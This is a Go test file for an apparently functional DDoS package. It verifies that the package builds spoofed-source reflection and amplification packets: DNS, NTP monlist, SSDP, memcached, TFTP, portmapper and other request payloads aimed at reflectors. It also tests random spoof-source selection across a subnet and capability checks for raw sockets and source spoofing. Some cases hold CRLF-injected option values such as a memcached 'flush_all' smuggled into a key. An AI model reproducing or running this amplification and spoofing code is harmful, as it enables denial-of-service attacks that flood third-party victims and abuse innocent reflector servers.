package ddos

import (
	"bytes"
	"encoding/binary"
	"net"
	"testing"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
)

func ampJob(method string, options map[string]any) *job {
	return &job{req: JobRequest{Method: method, Options: options}}
}

func TestAmplificationRequestsAreProtocolSpecific(t *testing.T) {
	dns, err := buildAmplificationPayload(ampJob("dns_amplification", map[string]any{
		"dns": map[string]any{"qname": "victim.example", "qtype": "MX"},
	}))
	if err != nil {
		t.Fatal(err)
	}
	if len(dns) < 12 || dns[2] != 0x01 || dns[3] != 0x00 || dns[5] != 1 {
		t.Fatalf("bad DNS header: %x", dns[:12])
	}
	if !bytes.Contains(dns, []byte{6, 'v', 'i', 'c', 't', 'i', 'm', 7, 'e', 'x', 'a', 'm', 'p', 'l', 'e', 0, 0, 15, 0, 1}) {
		t.Fatalf("DNS question not encoded: %x", dns)
	}
	mdns, err := buildAmplificationPayload(ampJob("mdns_amplification", nil))
	if err != nil || mdns[2] != 0 || mdns[3] != 0 || !bytes.Contains(mdns, []byte("_dns-sd")) {
		t.Fatalf("bad mDNS query: %x err=%v", mdns, err)
	}
	llmnr, err := buildAmplificationPayload(ampJob("llmnr_amplification", nil))
	if err != nil || len(llmnr) < 18 || llmnr[2] != 0 || llmnr[3] != 0 {
		t.Fatalf("bad LLMNR query: %x err=%v", llmnr, err)
	}

	ntp, err := buildAmplificationPayload(ampJob("ntp_amplification", nil))
	if err != nil || len(ntp) != 44 || ntp[0] != 0x17 || ntp[2] != 3 || ntp[3] != 42 {
		t.Fatalf("bad NTP monlist request: %x err=%v", ntp, err)
	}
	readvar, err := buildAmplificationPayload(ampJob("ntp_amplification", map[string]any{"ntp": map[string]any{"mode": "readvar"}}))
	if err != nil || len(readvar) != 12 || readvar[0] != 0x16 || readvar[1] != 1 {
		t.Fatalf("bad NTP READVAR request: %x err=%v", readvar, err)
	}

	ssdp, err := buildAmplificationPayload(ampJob("ssdp_amplification", map[string]any{"ssdp": map[string]any{"st": "upnp:rootdevice", "mx": float64(2)}}))
	if err != nil || !bytes.HasPrefix(ssdp, []byte("M-SEARCH * HTTP/1.1\r\n")) || !bytes.Contains(ssdp, []byte("ST: upnp:rootdevice\r\n")) || !bytes.Contains(ssdp, []byte("MX: 2\r\n")) {
		t.Fatalf("bad SSDP M-SEARCH: %q err=%v", ssdp, err)
	}
	mc, err := buildAmplificationPayload(ampJob("memcached_amplification", nil))
	if err != nil || string(mc) != "stats\r\n" {
		t.Fatalf("bad memcached stats: %q err=%v", mc, err)
	}
	mc, err = buildAmplificationPayload(ampJob("memcached_amplification", map[string]any{"memcached": map[string]any{"key": "amp-key"}}))
	if err != nil || string(mc) != "get amp-key\r\n" {
		t.Fatalf("bad memcached get: %q err=%v", mc, err)
	}
	for _, id := range []string{"chargen_amplification", "qotd_amplification"} {
		p, err := buildAmplificationPayload(ampJob(id, nil))
		if err != nil || len(p) == 0 || len(p) > 8 {
			t.Fatalf("bad %s request: %x err=%v", id, p, err)
		}
	}
	tftp, err := buildAmplificationPayload(ampJob("tftp_amplification", nil))
	if err != nil || !bytes.Equal(tftp, []byte{0, 1, 'b', 'o', 'o', 't', '.', 'b', 'i', 'n', 0, 'o', 'c', 't', 'e', 't', 0}) {
		t.Fatalf("bad TFTP RRQ: %x err=%v", tftp, err)
	}
	pm, err := buildAmplificationPayload(ampJob("portmapper_amplification", nil))
	if err != nil || len(pm) != 40 || binary.BigEndian.Uint32(pm[8:12]) != 2 || binary.BigEndian.Uint32(pm[12:16]) != 100000 || binary.BigEndian.Uint32(pm[20:24]) != 4 {
		t.Fatalf("bad portmapper CALL: %x err=%v", pm, err)
	}
}

func TestAmplificationRejectsBadOptions(t *testing.T) {
	cases := []*job{
		ampJob("ssdp_amplification", map[string]any{"ssdp": map[string]any{"st": "ssdp:all\r\nInjected: 1"}}),
		ampJob("memcached_amplification", map[string]any{"memcached": map[string]any{"key": "x\r\nflush_all"}}),
		ampJob("tftp_amplification", map[string]any{"tftp": map[string]any{"mode": "bogus"}}),
		ampJob("ntp_amplification", map[string]any{"ntp": map[string]any{"mode": "bogus"}}),
		ampJob("portmapper_amplification", map[string]any{"portmapper": map[string]any{"proc": float64(-1)}}),
	}
	for _, j := range cases {
		if _, err := buildAmplificationPayload(j); err == nil {
			t.Fatalf("%s accepted invalid options", j.req.Method)
		}
	}
	// Start-time validation must reject the same bad options rather than
	// creating a job that fails on every packet.
	badReq := JobRequest{
		Method: "coap_amplification", Reflectors: []string{"198.51.100.1"}, SpoofSource: "192.0.2.1",
		Options: map[string]any{"coap": map[string]any{"method": "PATCH"}},
	}
	if err := ValidateAmplificationRequest(&badReq, badReq.Method); err == nil {
		t.Fatal("invalid CoAP method was accepted at job start")
	}
}

func TestBuildIPv4UDPPacketLayoutAndChecksums(t *testing.T) {
	payload := []byte("amplification-payload")
	pkt, err := buildIPv4UDPPacket(net.ParseIP("192.0.2.25"), net.ParseIP("198.51.100.53"), 40000, 11211, payload, 0x1234)
	if err != nil {
		t.Fatal(err)
	}
	if len(pkt) != 20+8+len(payload) {
		t.Fatalf("length=%d", len(pkt))
	}
	if checksum(pkt[:20]) != 0 {
		t.Fatalf("invalid IPv4 header checksum")
	}
	parsed := gopacket.NewPacket(pkt, layers.LayerTypeIPv4, gopacket.Default)
	ip, _ := parsed.Layer(layers.LayerTypeIPv4).(*layers.IPv4)
	udp, _ := parsed.Layer(layers.LayerTypeUDP).(*layers.UDP)
	if ip == nil || udp == nil {
		t.Fatalf("gopacket could not decode generated packet")
	}
	if !ip.SrcIP.Equal(net.ParseIP("192.0.2.25")) || !ip.DstIP.Equal(net.ParseIP("198.51.100.53")) || ip.Protocol != layers.IPProtocolUDP || ip.Length != uint16(len(pkt)) {
		t.Fatalf("bad IPv4 layer: %+v", ip)
	}
	if udp.SrcPort != 40000 || udp.DstPort != 11211 || !bytes.Equal(udp.Payload, payload) {
		t.Fatalf("bad UDP layer: %+v payload=%x", udp, udp.Payload)
	}
	udpBytes := pkt[20:]
	pseudo := make([]byte, 12+len(udpBytes))
	copy(pseudo[0:4], pkt[12:16])
	copy(pseudo[4:8], pkt[16:20])
	pseudo[9] = 17
	binary.BigEndian.PutUint16(pseudo[10:12], uint16(len(udpBytes)))
	copy(pseudo[12:], udpBytes)
	if checksum(pseudo) != 0 {
		t.Fatalf("invalid UDP checksum")
	}
	if _, err := buildIPv4UDPPacket(net.ParseIP("::1"), net.ParseIP("127.0.0.1"), 1, 2, nil, 1); err == nil {
		t.Fatal("IPv6 source accepted")
	}
	if _, err := buildIPv4UDPPacket(net.ParseIP("127.0.0.1"), net.ParseIP("127.0.0.2"), 0, 2, nil, 1); err == nil {
		t.Fatal("zero source port accepted")
	}
}

func TestValidateAmplificationRequestAndSpoofSource(t *testing.T) {
	req := JobRequest{Method: "dns_amplification", Target: "192.0.2.10:80", Reflectors: []string{"198.51.100.53:53", "198.51.100.53", "udp://198.51.100.54:5353"}, SpoofSource: "192.0.2.10"}
	if err := ValidateAmplificationRequest(&req, req.Method); err != nil {
		t.Fatal(err)
	}
	if len(req.Reflectors) != 2 || req.Reflectors[0] != "198.51.100.53:53" || req.Reflectors[1] != "198.51.100.54:5353" {
		t.Fatalf("reflectors not normalized/deduplicated: %v", req.Reflectors)
	}
	bad := []JobRequest{
		{Method: "dns_amplification", Reflectors: []string{}, SpoofSource: "192.0.2.10"},
		{Method: "dns_amplification", Reflectors: []string{"198.51.100.53:53"}},
		{Method: "dns_amplification", Reflectors: []string{"198.51.100.53:53"}, SpoofSource: "not-an-ip"},
		{Method: "dns_amplification", Reflectors: []string{"198.51.100.53:53"}, SpoofRange: "0.0.0.0/0"},
		{Method: "dns_amplification", Reflectors: []string{"198.51.100.53:notaport"}, SpoofSource: "192.0.2.10"},
	}
	for i, r := range bad {
		if err := ValidateAmplificationRequest(&r, r.Method); err == nil {
			t.Fatalf("bad request %d accepted", i)
		}
	}
	rng := JobRequest{Method: "dns_amplification", Reflectors: []string{"198.51.100.53"}, SpoofRange: "192.0.2.0/24"}
	if err := ValidateAmplificationRequest(&rng, rng.Method); err != nil {
		t.Fatal(err)
	}
	if rng.SpoofRange != "192.0.2.0/24" {
		t.Fatalf("range not normalized: %s", rng.SpoofRange)
	}
	for i := 0; i < 64; i++ {
		ip, err := chooseSpoofSource("", rng.SpoofRange)
		if err != nil {
			t.Fatal(err)
		}
		v4 := ip.To4()
		if v4 == nil || v4[0] != 192 || v4[1] != 0 || v4[2] != 2 || v4[3] == 0 || v4[3] == 255 {
			t.Fatalf("spoof source outside usable /24: %v", ip)
		}
	}
	if ip, err := chooseSpoofSource("192.0.2.77", "192.0.2.0/24"); err != nil || !ip.Equal(net.ParseIP("192.0.2.77")) {
		t.Fatalf("explicit source not preferred: %v %v", ip, err)
	}
}

func TestAmplificationRequiresRawAndSpoofCaps(t *testing.T) {
	sp, ok := LookupSpec("dns_amplification")
	if !ok || sp.Category != "amplification" || sp.TargetKind != "host_port" || sp.Unit != "packets" {
		t.Fatalf("bad amplification spec: %+v", sp)
	}
	if methodAvailable(sp, DDoSCaps{}) {
		t.Fatal("amplification advertised without capabilities")
	}
	if methodAvailable(sp, DDoSCaps{RawSocket: true}) {
		t.Fatal("amplification advertised without source spoof")
	}
	if !methodAvailable(sp, DDoSCaps{RawSocket: true, CanSpoofSource: true}) {
		t.Fatal("amplification unavailable with raw and spoof")
	}
	for id := range amplificationPorts {
		sp, ok := LookupSpec(id)
		if !ok || sp.Category != "amplification" {
			t.Fatalf("missing spec for %s", id)
		}
		if _, err := buildAmplificationPayload(ampJob(id, nil)); err != nil {
			t.Fatalf("default payload for %s: %v", id, err)
		}
	}
}
